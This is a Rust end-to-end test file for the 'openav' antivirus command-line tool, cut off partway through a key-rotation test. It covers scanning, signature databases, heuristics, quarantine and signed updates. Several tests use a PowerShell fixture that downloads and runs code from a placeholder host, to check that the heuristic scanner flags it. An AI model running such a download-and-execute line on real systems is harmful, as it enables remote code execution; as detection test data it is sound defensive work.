//! End-to-end tests for the `openav` binary.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::sync::atomic::{AtomicU64, Ordering};

use ed25519_dalek::SigningKey;
use openav_updates::UpdateManifest;
use sha2::{Digest, Sha256};

struct TempDir {
    path: PathBuf,
}

impl TempDir {
    fn new(label: &str) -> Self {
        static COUNTER: AtomicU64 = AtomicU64::new(0);
        let unique = COUNTER.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir().join(format!(
            "openav-cli-{label}-{}-{unique}",
            std::process::id()
        ));
        fs::create_dir_all(&path).unwrap();
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }

    fn write(&self, relative: &str, contents: &[u8]) -> PathBuf {
        let path = self.path.join(relative);
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).unwrap();
        }
        fs::write(&path, contents).unwrap();
        path
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.path);
    }
}

fn run<I, S>(args: I) -> Output
where
    I: IntoIterator<Item = S>,
    S: AsRef<std::ffi::OsStr>,
{
    Command::new(env!("CARGO_BIN_EXE_openav"))
        .args(args)
        .output()
        .expect("openav binary should run")
}

fn stdout(output: &Output) -> String {
    String::from_utf8_lossy(&output.stdout).into_owned()
}

fn stderr(output: &Output) -> String {
    String::from_utf8_lossy(&output.stderr).into_owned()
}

fn json(output: &Output) -> serde_json::Value {
    serde_json::from_str(&stdout(output)).expect("output should be valid JSON")
}

fn sha256_hex(content: &[u8]) -> String {
    Sha256::digest(content)
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

#[test]
fn version_flag_works() {
    let output = run(["--version"]);
    assert!(output.status.success());
    let text = stdout(&output);
    assert!(text.contains("openav"));
    assert!(text.contains(env!("CARGO_PKG_VERSION")));
}

#[test]
fn help_lists_commands() {
    let output = run(["--help"]);
    assert!(output.status.success());
    let text = stdout(&output);
    for command in [
        "scan",
        "analyze",
        "quarantine",
        "history",
        "watch",
        "monitor",
        "update",
        "signatures",
        "status",
    ] {
        assert!(text.contains(command), "help should mention {command}");
    }
}

#[test]
fn status_reports_development_preview() {
    let output = run(["status"]);
    assert!(output.status.success());
    let text = stdout(&output);
    assert!(text.contains("development preview"));
    assert!(text.contains("not a substitute"));
}

#[test]
fn status_json_is_machine_readable() {
    let value = json(&run(["status", "--json"]));
    assert_eq!(value["tool"], "openav");
    assert_eq!(value["heuristics"], true);
    assert_eq!(value["file_analysis"], true);
    assert_eq!(value["threat_management"], true);
    assert_eq!(value["real_time_protection"], false);
    assert!(value["signature_database"]["signatures"].as_u64().unwrap() >= 1);
}

#[test]
fn clean_file_scan_exits_zero() {
    let dir = TempDir::new("clean");
    let file = dir.write("hello.txt", b"ordinary clean content");
    let output = run(["scan", "file", file.to_str().unwrap()]);
    assert!(output.status.success());
    assert!(stdout(&output).contains("no detections"));
}

#[test]
fn signature_match_exits_one_and_reports_detection() {
    let dir = TempDir::new("detection");
    let content = b"harmless fixture content";
    let file = dir.write("sample.bin", content);
    let database = dir.write(
        "test.sigdb",
        format!(
            "openav-sigdb 1\nname Test Database\nsha256 {} high malware Test.Signature\n",
            sha256_hex(content)
        )
        .as_bytes(),
    );

    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--signatures",
        database.to_str().unwrap(),
        "--json",
    ]);
    assert_eq!(output.status.code(), Some(1), "stderr: {}", stderr(&output));

    let value = json(&output);
    let report = &value["report"];
    assert_eq!(report["files_scanned"], 1);
    assert_eq!(report["detections"][0]["threat_name"], "Test.Signature");
    assert_eq!(report["detections"][0]["detector"], "signature");
    assert_eq!(report["detections"][0]["classification"], "malware");
    assert_eq!(report["detections"][0]["severity"], "high");
}

#[test]
fn directory_scan_recurses_when_requested() {
    let dir = TempDir::new("directory");
    dir.write("a.txt", b"a");
    dir.write("sub/b.txt", b"b");

    let flat = json(&run([
        "scan",
        "directory",
        dir.path().to_str().unwrap(),
        "--json",
    ]));
    assert_eq!(flat["report"]["files_scanned"], 1);

    let recursive = json(&run([
        "scan",
        "directory",
        dir.path().to_str().unwrap(),
        "--recursive",
        "--json",
    ]));
    assert_eq!(recursive["report"]["files_scanned"], 2);
    assert!(
        recursive["report"]["detections"]
            .as_array()
            .unwrap()
            .is_empty()
    );
}

#[test]
fn exclusions_are_applied_and_reported() {
    let dir = TempDir::new("exclude");
    dir.write("keep.txt", b"keep");
    dir.write("drop.tmp", b"drop");

    let value = json(&run([
        "scan",
        "directory",
        dir.path().to_str().unwrap(),
        "--recursive",
        "--exclude",
        "*.tmp",
        "--json",
    ]));
    assert_eq!(value["report"]["files_scanned"], 1);
    assert_eq!(value["report"]["files_skipped"], 1);
}

#[test]
fn missing_path_exits_two() {
    let dir = TempDir::new("missing");
    let missing = dir.path().join("does-not-exist");
    let output = run(["scan", "file", missing.to_str().unwrap()]);
    assert_eq!(output.status.code(), Some(2));
    assert!(stderr(&output).contains("error:"));
}

#[test]
fn invalid_signature_database_exits_two() {
    let dir = TempDir::new("bad-db");
    let file = dir.write("x.txt", b"x");
    let database = dir.write("bad.sigdb", b"this is not a database\n");

    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--signatures",
        database.to_str().unwrap(),
    ]);
    assert_eq!(output.status.code(), Some(2));
    assert!(stderr(&output).contains("invalid signature database"));
}

#[test]
fn signatures_info_reports_database_metadata() {
    let value = json(&run(["signatures", "info", "--json"]));
    assert_eq!(value["format_version"], 2);
    assert_eq!(value["algorithm"], "sha256");
    assert!(value["signatures"].as_u64().unwrap() >= 1);
}

#[test]
fn signatures_add_stats_and_verify() {
    let dir = TempDir::new("sigdb-add");
    let file = dir.write("sample.bin", b"sample content for the database");
    let database = dir.path().join("local.sigdb");
    let database_arg = database.to_str().unwrap();

    let added = run([
        "signatures",
        "add",
        file.to_str().unwrap(),
        "--db",
        database_arg,
        "--name",
        "Test.Added",
        "--source",
        "unit-test",
        "--license",
        "mit",
        "--json",
    ]);
    assert!(added.status.success(), "stderr: {}", stderr(&added));
    let value = json(&added);
    assert_eq!(value["added"], true);
    assert_eq!(value["threat_name"], "Test.Added");
    assert_eq!(value["sha256"].as_str().unwrap().len(), 64);

    let again = json(&run([
        "signatures",
        "add",
        file.to_str().unwrap(),
        "--db",
        database_arg,
        "--name",
        "Test.Added",
        "--source",
        "unit-test",
        "--license",
        "mit",
        "--json",
    ]));
    assert_eq!(again["added"], false);

    let stats = json(&run([
        "signatures",
        "stats",
        "--db",
        database_arg,
        "--json",
    ]));
    assert_eq!(stats["entries"], 1);
    assert_eq!(stats["by_source"]["unit-test"], 1);
    assert_eq!(stats["by_license"]["mit"], 1);

    let verified = run(["signatures", "verify", "--db", database_arg]);
    assert!(verified.status.success(), "stderr: {}", stderr(&verified));
    assert!(stdout(&verified).contains("valid"));
}

#[test]
fn signatures_verify_reports_invalid_database() {
    let dir = TempDir::new("sigdb-invalid");
    let database = dir.write("bad.sigdb", b"openav-sigdb 9\n");
    let output = run([
        "signatures",
        "verify",
        "--db",
        database.to_str().unwrap(),
        "--json",
    ]);
    assert_eq!(output.status.code(), Some(2));
    let value = json(&output);
    assert_eq!(value["valid"], false);
    assert!(value["error"].as_str().unwrap().contains("unsupported"));
}

#[test]
fn signatures_merge_resolves_conflicts_by_policy() {
    let dir = TempDir::new("sigdb-merge");
    let file = dir.write("sample.bin", b"merge content");
    let database_a = dir.path().join("a.sigdb");
    let database_b = dir.path().join("b.sigdb");
    for (database, name) in [(&database_a, "Name.A"), (&database_b, "Name.B")] {
        let output = run([
            "signatures",
            "add",
            file.to_str().unwrap(),
            "--db",
            database.to_str().unwrap(),
            "--name",
            name,
        ]);
        assert!(output.status.success(), "stderr: {}", stderr(&output));
    }

    let merged = dir.path().join("merged.sigdb");
    let conflict = run([
        "signatures",
        "merge",
        database_a.to_str().unwrap(),
        database_b.to_str().unwrap(),
        "--output",
        merged.to_str().unwrap(),
    ]);
    assert_eq!(conflict.status.code(), Some(2));
    assert!(!merged.exists());

    let output = run([
        "signatures",
        "merge",
        database_a.to_str().unwrap(),
        database_b.to_str().unwrap(),
        "--output",
        merged.to_str().unwrap(),
        "--on-conflict",
        "first",
        "--json",
    ]);
    assert!(output.status.success(), "stderr: {}", stderr(&output));
    let value = json(&output);
    assert_eq!(value["entries"], 1);
    assert_eq!(value["conflicts"], 1);
    assert_eq!(value["inputs"][0]["added"], 1);
}

#[test]
fn analyze_file_reports_script_structure() {
    let dir = TempDir::new("analyze-script");
    let file = dir.write(
        "loader.ps1",
        b"$client = New-Object Net.WebClient\nInvoke-Expression $client.DownloadString('http://example.invalid/x')\n",
    );

    let output = run(["analyze", "file", file.to_str().unwrap(), "--json"]);
    assert!(output.status.success(), "stderr: {}", stderr(&output));

    let value = json(&output);
    let analysis = &value["analysis"];
    assert_eq!(analysis["format"], "text");
    assert_eq!(analysis["script"]["language"], "powershell");
    assert_eq!(analysis["script"]["detected_by"], "extension");
    assert!(!analysis["indicators"].as_array().unwrap().is_empty());
}

#[test]
fn analyze_file_reports_elf_header() {
    let dir = TempDir::new("analyze-elf");
    let mut header = vec![0u8; 64];
    header[..4].copy_from_slice(b"\x7fELF");
    header[4] = 2; // 64-bit
    header[5] = 1; // little endian
    header[18..20].copy_from_slice(&62u16.to_le_bytes()); // x86-64
    let file = dir.write("sample.bin", &header);

    let output = run(["analyze", "file", file.to_str().unwrap(), "--json"]);
    assert!(output.status.success(), "stderr: {}", stderr(&output));

    let value = json(&output);
    assert_eq!(value["analysis"]["format"], "elf");
    assert_eq!(value["analysis"]["elf"]["machine"], 62);
}

#[test]
fn analyze_missing_file_exits_two() {
    let dir = TempDir::new("analyze-missing");
    let missing = dir.path().join("nope.bin");
    let output = run(["analyze", "file", missing.to_str().unwrap()]);
    assert_eq!(output.status.code(), Some(2));
    assert!(stderr(&output).contains("error:"));
}

#[test]
fn heuristic_scan_flags_suspicious_script() {
    let dir = TempDir::new("heuristic-scan");
    let file = dir.write(
        "loader.ps1",
        b"$c = New-Object Net.WebClient\nInvoke-Expression $c.DownloadString('http://example.invalid/x')\n",
    );

    let output = run(["scan", "file", file.to_str().unwrap(), "--json"]);
    assert_eq!(output.status.code(), Some(1), "stderr: {}", stderr(&output));

    let value = json(&output);
    let detections = value["report"]["detections"].as_array().unwrap();
    assert!(detections.iter().any(|detection| {
        detection["detector"] == "heuristic" && detection["classification"] == "suspicious"
    }));
}

#[test]
fn no_heuristics_flag_disables_scoring() {
    let dir = TempDir::new("heuristic-off");
    let file = dir.write(
        "loader.ps1",
        b"$c = New-Object Net.WebClient\nInvoke-Expression $c.DownloadString('http://example.invalid/x')\n",
    );

    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--no-heuristics",
        "--json",
    ]);
    assert!(output.status.success(), "stderr: {}", stderr(&output));
    let value = json(&output);
    assert!(value["report"]["detections"].as_array().unwrap().is_empty());
}

#[test]
fn analyze_reports_heuristic_score_and_rules() {
    let dir = TempDir::new("analyze-heuristics");
    let file = dir.write(
        "loader.ps1",
        b"$c = New-Object Net.WebClient\nInvoke-Expression $c.DownloadString('http://example.invalid/x')\n",
    );

    let value = json(&run(["analyze", "file", file.to_str().unwrap(), "--json"]));
    let heuristics = &value["heuristics"];
    assert!(heuristics["score"].as_u64().unwrap() >= 50);
    assert_eq!(heuristics["triggered"], true);
    assert!(!heuristics["matched_rules"].as_array().unwrap().is_empty());
}

fn signature_db(dir: &TempDir, content: &[u8]) -> PathBuf {
    dir.write(
        "test.sigdb",
        format!(
            "openav-sigdb 1\nname Test Database\nsha256 {} high malware Test.Threat\n",
            sha256_hex(content)
        )
        .as_bytes(),
    )
}

fn scan_with_actions(file: &Path, database: &Path, data_dir: &Path, extra: &[&str]) -> Output {
    let mut args = vec![
        "scan",
        "file",
        file.to_str().unwrap(),
        "--signatures",
        database.to_str().unwrap(),
        "--data-dir",
        data_dir.to_str().unwrap(),
    ];
    args.extend_from_slice(extra);
    run(args)
}

#[test]
fn quarantine_restore_workflow() {
    let dir = TempDir::new("quarantine-flow");
    let content = b"quarantine fixture";
    let file = dir.write("sample.bin", content);
    let database = signature_db(&dir, content);
    let data_dir = dir.path().join("data");
    let data_arg = data_dir.to_str().unwrap();

    let output = scan_with_actions(&file, &database, &data_dir, &["--quarantine", "--json"]);
    assert_eq!(output.status.code(), Some(1), "stderr: {}", stderr(&output));
    assert!(!file.exists(), "detected file should be quarantined");

    let value = json(&output);
    let threat_id = value["threat_actions"][0]["id"]
        .as_str()
        .unwrap()
        .to_string();
    assert_eq!(value["threat_actions"][0]["action"], "quarantined");

    let listed = json(&run([
        "quarantine",
        "list",
        "--data-dir",
        data_arg,
        "--json",
    ]));
    let entries = listed["quarantine"].as_array().unwrap();
    assert_eq!(entries.len(), 1);
    assert_eq!(entries[0]["id"], threat_id);

    let restored = run([
        "quarantine",
        "restore",
        threat_id.as_str(),
        "--data-dir",
        data_arg,
    ]);
    assert!(restored.status.success(), "stderr: {}", stderr(&restored));
    assert_eq!(fs::read(&file).unwrap(), content);

    let listed = json(&run([
        "quarantine",
        "list",
        "--data-dir",
        data_arg,
        "--json",
    ]));
    assert!(listed["quarantine"].as_array().unwrap().is_empty());

    let history = json(&run(["history", "list", "--data-dir", data_arg, "--json"]));
    assert_eq!(history["history"][0]["action"], "restored");
}

#[test]
fn heuristic_quarantine_requires_opt_in() {
    let dir = TempDir::new("quarantine-heuristic");
    let file = dir.write(
        "loader.ps1",
        b"$c = New-Object Net.WebClient\nInvoke-Expression $c.DownloadString('http://example.invalid/x')\n",
    );
    let data_dir = dir.path().join("data");
    let data_arg = data_dir.to_str().unwrap();

    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--quarantine",
        "--data-dir",
        data_arg,
    ]);
    assert_eq!(output.status.code(), Some(1));
    assert!(
        file.exists(),
        "suspicious finding must not be quarantined by default"
    );
    let listed = json(&run([
        "quarantine",
        "list",
        "--data-dir",
        data_arg,
        "--json",
    ]));
    assert!(listed["quarantine"].as_array().unwrap().is_empty());

    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--quarantine",
        "--quarantine-suspicious",
        "--data-dir",
        data_arg,
    ]);
    assert_eq!(output.status.code(), Some(1));
    assert!(!file.exists());
    let listed = json(&run([
        "quarantine",
        "list",
        "--data-dir",
        data_arg,
        "--json",
    ]));
    assert_eq!(listed["quarantine"].as_array().unwrap().len(), 1);
}

#[test]
fn history_records_detections_and_false_positives() {
    let dir = TempDir::new("history-flow");
    let content = b"history fixture";
    let file = dir.write("sample.bin", content);
    let database = signature_db(&dir, content);
    let data_dir = dir.path().join("data");
    let data_arg = data_dir.to_str().unwrap();

    let output = scan_with_actions(&file, &database, &data_dir, &["--history"]);
    assert_eq!(output.status.code(), Some(1));
    assert!(file.exists(), "history alone must not touch the file");

    let history = json(&run(["history", "list", "--data-dir", data_arg, "--json"]));
    let threat_id = history["history"][0]["id"].as_str().unwrap().to_string();
    assert_eq!(history["history"][0]["action"], "detected");

    let marked = run([
        "history",
        "false-positive",
        threat_id.as_str(),
        "--note",
        "legitimate tool",
        "--data-dir",
        data_arg,
    ]);
    assert!(marked.status.success(), "stderr: {}", stderr(&marked));

    let history = json(&run(["history", "list", "--data-dir", data_arg, "--json"]));
    assert_eq!(history["history"][0]["action"], "reported-false-positive");
    assert_eq!(history["history"][0]["note"], "legitimate tool");
}

#[test]
fn quarantine_remove_deletes_entry() {
    let dir = TempDir::new("quarantine-remove");
    let content = b"remove fixture";
    let file = dir.write("sample.bin", content);
    let database = signature_db(&dir, content);
    let data_dir = dir.path().join("data");
    let data_arg = data_dir.to_str().unwrap();

    let output = scan_with_actions(&file, &database, &data_dir, &["--quarantine"]);
    assert_eq!(output.status.code(), Some(1));

    let listed = json(&run([
        "quarantine",
        "list",
        "--data-dir",
        data_arg,
        "--json",
    ]));
    let threat_id = listed["quarantine"][0]["id"].as_str().unwrap().to_string();

    let removed = run([
        "quarantine",
        "remove",
        threat_id.as_str(),
        "--data-dir",
        data_arg,
    ]);
    assert!(removed.status.success(), "stderr: {}", stderr(&removed));

    let listed = json(&run([
        "quarantine",
        "list",
        "--data-dir",
        data_arg,
        "--json",
    ]));
    assert!(listed["quarantine"].as_array().unwrap().is_empty());
}

fn update_database(label: &str, entries: usize) -> String {
    let mut text = format!("openav-sigdb 1\nname Update Database {label}\n");
    for index in 0..entries {
        text.push_str(&format!(
            "sha256 {} high malware Update.Sig{index}\n",
            format!("{index:02x}").repeat(32)
        ));
    }
    text
}

fn publish_update(
    dir: &TempDir,
    version: &str,
    database: &str,
    signing_key: &SigningKey,
    next_key: Option<&ed25519_dalek::VerifyingKey>,
) -> PathBuf {
    let source = dir.path().join(format!("source-{version}"));
    fs::create_dir_all(&source).unwrap();

    let manifest = openav_updates::sign_manifest_with_next(
        signing_key,
        version,
        "openav.sigdb",
        database.as_bytes(),
        next_key,
    )
    .unwrap();

    fs::write(
        source.join("manifest.json"),
        serde_json::to_vec_pretty(&manifest).unwrap(),
    )
    .unwrap();
    fs::write(source.join("openav.sigdb"), database).unwrap();
    source
}

fn write_public_key(dir: &TempDir, signing_key: &SigningKey) -> PathBuf {
    let decoy = SigningKey::from_bytes(&[9u8; 32]);
    dir.write(
        "trusted.pub",
        format!(
            "# test keys: first is a decoy, second is trusted\n{}\n{}\n",
            openav_core::hex::encode(decoy.verifying_key().as_bytes()),
            openav_core::hex::encode(signing_key.verifying_key().as_bytes())
        )
        .as_bytes(),
    )
}

#[test]
fn update_apply_status_and_rollback() {
    let dir = TempDir::new("update-flow");
    let signing_key = SigningKey::from_bytes(&[7u8; 32]);
    let public_key = write_public_key(&dir, &signing_key);
    let data_dir = dir.path().join("data");
    let data_arg = data_dir.to_str().unwrap();

    let database_v1 = update_database("v1", 1);
    let database_v2 = update_database("v2", 2);
    let source_v1 = publish_update(&dir, "2026.01.01", &database_v1, &signing_key, None);
    let source_v2 = publish_update(&dir, "2026.02.01", &database_v2, &signing_key, None);
    let public_arg = public_key.to_str().unwrap();

    let applied = run([
        "update",
        "apply",
        "--source",
        source_v1.to_str().unwrap(),
        "--public-key",
        public_arg,
        "--data-dir",
        data_arg,
        "--json",
    ]);
    assert!(applied.status.success(), "stderr: {}", stderr(&applied));
    assert_eq!(json(&applied)["version"], "2026.01.01");

    let status = json(&run(["update", "status", "--data-dir", data_arg, "--json"]));
    assert_eq!(status["installed"], true);
    assert_eq!(status["state"]["version"], "2026.01.01");

    let applied = run([
        "update",
        "apply",
        "--source",
        source_v2.to_str().unwrap(),
        "--public-key",
        public_arg,
        "--data-dir",
        data_arg,
    ]);
    assert!(applied.status.success(), "stderr: {}", stderr(&applied));

    let status = json(&run(["update", "status", "--data-dir", data_arg, "--json"]));
    assert_eq!(status["state"]["version"], "2026.02.01");

    let rolled_back = run(["update", "rollback", "--data-dir", data_arg]);
    assert!(
        rolled_back.status.success(),
        "stderr: {}",
        stderr(&rolled_back)
    );

    let status = json(&run(["update", "status", "--data-dir", data_arg, "--json"]));
    assert_eq!(status["state"]["version"], "2026.01.01");
}

#[test]
fn update_rejects_tampered_manifest() {
    let dir = TempDir::new("update-tamper");
    let signing_key = SigningKey::from_bytes(&[7u8; 32]);
    let public_key = write_public_key(&dir, &signing_key);
    let data_dir = dir.path().join("data");
    let database = update_database("v1", 1);
    let source = publish_update(&dir, "2026.01.01", &database, &signing_key, None);

    let manifest_path = source.join("manifest.json");
    let mut manifest: UpdateManifest =
        serde_json::from_slice(&fs::read(&manifest_path).unwrap()).unwrap();
    manifest.database_version = "2026.09.09".to_string();
    fs::write(
        &manifest_path,
        serde_json::to_vec_pretty(&manifest).unwrap(),
    )
    .unwrap();

    let output = run([
        "update",
        "apply",
        "--source",
        source.to_str().unwrap(),
        "--public-key",
        public_key.to_str().unwrap(),
        "--data-dir",
        data_dir.to_str().unwrap(),
    ]);
    assert_eq!(output.status.code(), Some(2));
    assert!(stderr(&output).contains("signature"));
}

#[test]
fn scans_use_installed_database_when_data_dir_is_given() {
    let dir = TempDir::new("installed-db");
    let signing_key = SigningKey::from_bytes(&[7u8; 32]);
    let public_key = write_public_key(&dir, &signing_key);
    let data_dir = dir.path().join("data");
    let data_arg = data_dir.to_str().unwrap();

    let content = b"installed database fixture";
    let file = dir.write("sample.bin", content);
    let database_text = format!(
        "openav-sigdb 2\nname Installed Test\nsha256 {} high malware internal mit Installed.Sig\n",
        sha256_hex(content)
    );
    let source = publish_update(&dir, "2026.03.01", &database_text, &signing_key, None);

    let applied = run([
        "update",
        "apply",
        "--source",
        source.to_str().unwrap(),
        "--public-key",
        public_key.to_str().unwrap(),
        "--data-dir",
        data_arg,
    ]);
    assert!(applied.status.success(), "stderr: {}", stderr(&applied));

    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--data-dir",
        data_arg,
        "--json",
    ]);
    assert_eq!(output.status.code(), Some(1), "stderr: {}", stderr(&output));
    let value = json(&output);
    assert_eq!(
        value["report"]["detections"][0]["threat_name"],
        "Installed.Sig"
    );
}

#[test]
fn monitor_runs_for_a_bounded_duration() {
    let output = run([
        "monitor",
        "--duration",
        "1",
        "--interval-ms",
        "100",
        "--json",
    ]);
    assert!(
        matches!(output.status.code(), Some(0) | Some(1)),
        "stderr: {}",
        stderr(&output)
    );
    for line in stdout(&output).lines() {
        let value: serde_json::Value = serde_json::from_str(line).unwrap();
        assert!(value["detection"]["threat_name"].is_string());
        assert!(value["process"]["pid"].is_number());
    }
}

#[test]
fn update_keygen_writes_key_pair() {
    let dir = TempDir::new("update-keygen");
    let output_dir = dir.path().join("keys");
    let output = run([
        "update",
        "keygen",
        "--output",
        output_dir.to_str().unwrap(),
        "--json",
    ]);
    assert!(output.status.success(), "stderr: {}", stderr(&output));

    let value = json(&output);
    assert!(Path::new(value["private_key"].as_str().unwrap()).is_file());
    assert!(Path::new(value["public_key"].as_str().unwrap()).is_file());
    assert_eq!(value["public_key_hex"].as_str().unwrap().len(), 64);
}

#[test]
fn signed_update_channel_round_trip() {
    let dir = TempDir::new("update-channel");
    let keys = dir.path().join("keys");
    let keygen = run([
        "update",
        "keygen",
        "--output",
        keys.to_str().unwrap(),
        "--json",
    ]);
    assert!(keygen.status.success(), "stderr: {}", stderr(&keygen));
    let key_value = json(&keygen);
    let public_key = PathBuf::from(key_value["public_key"].as_str().unwrap());
    let private_key = PathBuf::from(key_value["private_key"].as_str().unwrap());

    let channel = dir.path().join("channel");
    fs::create_dir_all(&channel).unwrap();
    let database_text = format!(
        "openav-sigdb 2\nname Signed Channel\nsha256 {} high malware internal mit Signed.Threat\n",
        "ab".repeat(32)
    );
    fs::write(channel.join("openav.sigdb"), &database_text).unwrap();

    let signed = run([
        "update",
        "sign",
        "--source",
        channel.to_str().unwrap(),
        "--private-key",
        private_key.to_str().unwrap(),
        "--version",
        "2026.06.01",
        "--json",
    ]);
    assert!(signed.status.success(), "stderr: {}", stderr(&signed));
    assert!(channel.join("manifest.json").is_file());

    let data_dir = dir.path().join("data");
    let applied = run([
        "update",
        "apply",
        "--source",
        channel.to_str().unwrap(),
        "--public-key",
        public_key.to_str().unwrap(),
        "--data-dir",
        data_dir.to_str().unwrap(),
        "--json",
    ]);
    assert!(applied.status.success(), "stderr: {}", stderr(&applied));
    assert_eq!(json(&applied)["version"], "2026.06.01");
}

fn toml_path(path: &Path) -> String {
    path.to_string_lossy().replace('\\', "/")
}

#[test]
fn config_file_supplies_scan_defaults() {
    let dir = TempDir::new("config-scan");
    let samples = dir.path().join("samples");
    let content = b"config fixture content";
    dir.write("samples/evil.bin", content);
    dir.write("samples/skip.tmp", b"excluded");
    dir.write("samples/nested/deep.bin", content);

    let database = dir.write(
        "config.sigdb",
        format!(
            "openav-sigdb 2\nname Config Database\nsha256 {} high malware config mit Config.Sig\n",
            sha256_hex(content)
        )
        .as_bytes(),
    );
    let config_path = dir.write(
        "openav.toml",
        format!(
            "[scan]\nrecursive = true\nexclude = [\"*.tmp\"]\n\n[signatures]\npath = \"{}\"\n",
            toml_path(&database)
        )
        .as_bytes(),
    );

    let output = run([
        "scan",
        "directory",
        samples.to_str().unwrap(),
        "--config",
        config_path.to_str().unwrap(),
        "--json",
    ]);
    assert_eq!(output.status.code(), Some(1), "stderr: {}", stderr(&output));

    let value = json(&output);
    assert_eq!(value["report"]["files_scanned"], 2);
    assert_eq!(value["report"]["detections"].as_array().unwrap().len(), 2);
    assert_eq!(
        value["report"]["detections"][0]["threat_name"],
        "Config.Sig"
    );
    assert!(value["report"]["files_skipped"].as_u64().unwrap() >= 1);
}

#[test]
fn cli_signature_flag_overrides_config() {
    let dir = TempDir::new("config-override");
    let content = b"override content";
    let file = dir.write("sample.bin", content);
    let wrong_database = dir.write(
        "wrong.sigdb",
        format!(
            "openav-sigdb 2\nname Wrong\nsha256 {} high malware a mit Wrong.Sig\n",
            sha256_hex(b"different content")
        )
        .as_bytes(),
    );
    let right_database = dir.write(
        "right.sigdb",
        format!(
            "openav-sigdb 2\nname Right\nsha256 {} high malware b mit Override.Sig\n",
            sha256_hex(content)
        )
        .as_bytes(),
    );
    let config_path = dir.write(
        "openav.toml",
        format!("[signatures]\npath = \"{}\"\n", toml_path(&wrong_database)).as_bytes(),
    );

    let from_config = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--config",
        config_path.to_str().unwrap(),
        "--json",
    ]);
    assert!(from_config.status.success());
    assert!(
        json(&from_config)["report"]["detections"]
            .as_array()
            .unwrap()
            .is_empty()
    );

    let overridden = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--config",
        config_path.to_str().unwrap(),
        "--signatures",
        right_database.to_str().unwrap(),
        "--json",
    ]);
    assert_eq!(overridden.status.code(), Some(1));
    assert_eq!(
        json(&overridden)["report"]["detections"][0]["threat_name"],
        "Override.Sig"
    );
}

#[test]
fn invalid_config_exits_two() {
    let dir = TempDir::new("config-invalid");
    let config_path = dir.write("bad.toml", b"[scan]\nnot_a_field = true\n");
    let output = run(["status", "--config", config_path.to_str().unwrap()]);
    assert_eq!(output.status.code(), Some(2));
    assert!(stderr(&output).contains("invalid config"));
}

#[test]
fn allowlist_suppresses_detection() {
    let dir = TempDir::new("allowlist-flow");
    let content = b"allowlist fixture";
    let file = dir.write("sample.bin", content);
    let database = signature_db(&dir, content);
    let data_dir = dir.path().join("data");
    let data_arg = data_dir.to_str().unwrap();

    let added = run([
        "allowlist",
        "add",
        file.to_str().unwrap(),
        "--data-dir",
        data_arg,
        "--note",
        "test fixture",
        "--json",
    ]);
    assert!(added.status.success(), "stderr: {}", stderr(&added));
    let added_value = json(&added);
    assert_eq!(added_value["added"], true);
    let digest = added_value["sha256"].as_str().unwrap().to_string();

    let listed = json(&run([
        "allowlist",
        "list",
        "--data-dir",
        data_arg,
        "--json",
    ]));
    assert_eq!(listed["allowlist"].as_array().unwrap().len(), 1);

    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--signatures",
        database.to_str().unwrap(),
        "--data-dir",
        data_arg,
        "--json",
    ]);
    assert!(output.status.success(), "stderr: {}", stderr(&output));
    let value = json(&output);
    assert_eq!(value["report"]["files_allowed"], 1);
    assert!(value["report"]["detections"].as_array().unwrap().is_empty());

    let removed = run([
        "allowlist",
        "remove",
        digest.as_str(),
        "--data-dir",
        data_arg,
    ]);
    assert!(removed.status.success(), "stderr: {}", stderr(&removed));

    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--signatures",
        database.to_str().unwrap(),
        "--data-dir",
        data_arg,
        "--json",
    ]);
    assert_eq!(output.status.code(), Some(1));
}

#[test]
fn custom_pattern_rules_detect_files() {
    let dir = TempDir::new("patterns");
    let rules = dir.write(
        "test.toml",
        br#"
[[rule]]
id = "unit-pattern"
name = "Unit.Pattern"
severity = "high"
classification = "malware"
source = "unit-test"
license = "mit"
ascii = ["OPENAV-PATTERN-FIXTURE"]
"#,
    );
    let matching = dir.write("matching.bin", b"prefix OPENAV-PATTERN-FIXTURE suffix");
    let clean = dir.write("clean.bin", b"ordinary content");

    let output = run([
        "scan",
        "file",
        matching.to_str().unwrap(),
        "--rules",
        rules.to_str().unwrap(),
        "--json",
    ]);
    assert_eq!(output.status.code(), Some(1), "stderr: {}", stderr(&output));
    let value = json(&output);
    assert_eq!(
        value["report"]["detections"][0]["threat_name"],
        "Unit.Pattern"
    );
    assert_eq!(value["report"]["detections"][0]["detector"], "signature");

    let output = run([
        "scan",
        "file",
        clean.to_str().unwrap(),
        "--rules",
        rules.to_str().unwrap(),
        "--json",
    ]);
    assert!(output.status.success());
    assert!(
        json(&output)["report"]["detections"]
            .as_array()
            .unwrap()
            .is_empty()
    );
}

#[test]
fn invalid_pattern_rules_exit_two() {
    let dir = TempDir::new("patterns-invalid");
    let rules = dir.write("bad.toml", b"[[rule]]\nid = \"x\"\n");
    let file = dir.write("sample.bin", b"x");
    let output = run([
        "scan",
        "file",
        file.to_str().unwrap(),
        "--rules",
        rules.to_str().unwrap(),
    ]);
    assert_eq!(output.status.code(), Some(2));
    assert!(stderr(&output).contains("invalid pattern rules"));
}

#[test]
fn update_trust_supports_automated_key_rotation() {
    let dir = TempDir::new("update-rotation");
    let keys_first = dir.path().join("keys-first");
    let keys_next = dir.path().join("keys-next");

    let first = run([
        "update",
        "keygen",
        "--output",
        keys_first.to_str().unwrap(),
        "--json",
    ]);
    assert!(first.status.success(), "stderr: {}", stderr(&first));
    let first = json(&first);
    let first_public = PathBuf::from(first["public_key"].as_str().unwrap());
    let first_private = PathBuf::from(first["private_key"].as_str().unwrap());

    let next = run([
        "update",
        "keygen",
        "--output",
        keys_next.to_str().unwrap(),
        "--json",
    ]);
    assert!(next.status.success(), "stderr: {}", stderr(&next));
    let next = json(&next);
